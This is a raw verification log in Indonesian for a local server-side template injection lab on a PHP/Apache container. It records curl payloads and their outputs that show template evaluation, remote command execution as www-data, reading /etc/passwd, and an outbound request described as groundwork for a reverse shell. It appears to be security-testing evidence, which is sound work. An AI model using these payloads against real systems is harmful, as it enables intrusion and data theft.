# verification.md — bukti mentah

Lab: `ssti-lab` (php:8.2-apache, container `cf1ba50f3f07`), `http://127.0.0.1:8882/`, Apache sebagai
`www-data` (uid 33). Semua diambil dengan `curl -G --data-urlencode`, 2026-12-19 UTC. Kontainer dimatikan
setelah baris-baris ini dicatat.

## 1. Evaluasi minimal — `{{7*7}}` → 49, 3x stabil, HTTP 200

```
$ for i in 1 2 3; do curl -s -m 10 -w ' [HTTP %{http_code}]\n' -G --data-urlencode "tpl={{7*7}}" http://127.0.0.1:8882/ | grep -oE '<div id="out">[^<]*|\[HTTP [0-9]+\]'; done
<div id="out">49 [HTTP 200]
<div id="out">49 [HTTP 200]
<div id="out">49 [HTTP 200]
```

## 2. RCE — payload menghasilkan uid= (HTTP 200)

```
$ curl -s -m 10 -w ' [HTTP %{http_code}]\n' -G --data-urlencode "tpl={{ system('id') }}" http://127.0.0.1:8882/ | grep -oE 'uid=[^<]+|\[HTTP [0-9]+\]'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[HTTP 200]
```

```
$ curl -s -m 10 -G --data-urlencode "tpl={!! shell_exec('id;uname -a;wc -l </etc/passwd') !!}" http://127.0.0.1:8882/ | grep -oE 'uid=[^<]+|Linux [^<]+'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux cf1ba50f3f07 5.15.0-1116-kvm #121-Ubuntu SMP Thu Dec 3 07:16:12 UTC 2026 x86_64 GNU/Linux
```

## 3. Cocokkan identitas proses (bukti uid bukan karangan)

```
$ docker exec -u www-data ssti-lab id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## 4. Baca berkas — `/etc/passwd`

```
$ curl -s -m 10 -G --data-urlencode "tpl={{ implode('|', array_slice(file('/etc/passwd'),0,3)) }}" http://127.0.0.1:8882/ | grep -o 'root:[^<]*'
root:x:0:0:root:/root:/bin/bash
```

## 5. Egress (dasar reverse shell)

```
$ curl -s -m 10 -G --data-urlencode "tpl={!! shell_exec('curl -s -m3 -o /dev/null -w OK%{http_code} https://example.com') !!}" http://127.0.0.1:8882/ | grep -o 'OK[0-9]*'
OK200
```

## 6. Fingerprint mesin — `{{7*'7'}}` vs `{{'7'*7}}`

PHP eval: keduanya 49 (bukan Jinja2; `7777777` akan menandakan Jinja2).

```
$ curl -s -m 10 -G --data-urlencode "tpl={{7*'7'}}|{{'7'*7}}" http://127.0.0.1:8882/ | grep -o '<div id="out">[^<]*'
<div id="out">49|49
```

## 7. Kontrol positif escape + kontrol negatif

```
$ curl -s -m 10 -G --data-urlencode "tpl={{ '<b>x</b>' }}" http://127.0.0.1:8882/ | grep -o '<div id="out">.*</div>'
<div id="out">&lt;b&gt;x&lt;/b&gt;</div>

$ curl -s -m 10 -G --data-urlencode "tpl={{7*7}}" --data-urlencode "mode=rawblade" http://127.0.0.1:8882/ | grep -o '<div id="out">[^<]*'
<div id="out">{{7*7}}

$ curl -s -m 10 -G --data-urlencode "tpl={ 7*7 }" http://127.0.0.1:8882/ | grep -o '<div id="out">[^<]*'
<div id="out">{ 7*7 }
```

## Status
- Evaluasi `{{7*7}}` → `49` (3/3, HTTP 200): LULUS.
- RCE `uid=33(www-data)` + `uname -a` + `/etc/passwd`: LULUS.
- 2 kontrol negatif tidak dievaluasi: LULUS.
- `docker rm -f ssti-lab` dijalankan setelah semua baris di atas dicatat.
